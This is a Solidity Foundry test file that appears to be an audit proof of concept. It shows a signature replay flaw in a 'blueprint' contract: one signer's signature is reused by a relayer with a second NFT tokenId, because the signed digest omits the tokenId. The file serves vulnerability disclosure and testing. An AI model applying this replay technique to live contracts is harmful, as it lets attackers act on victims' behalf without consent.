// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L06_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);

        nft.mint(signer, 1);
        nft.mint(signer, 2);

        bytes32 pid = keccak256("proj-l06");
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First use of the signature with tokenId 1
        vm.prank(relayer);
        blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url, sig, 1);

        // Replay the same signature with tokenId 2 (digest does not bind tokenId)
        bool ok;
        vm.prank(relayer);
        try blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url, sig, 2) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "signature replay across tokenIds blocked");
    }
}

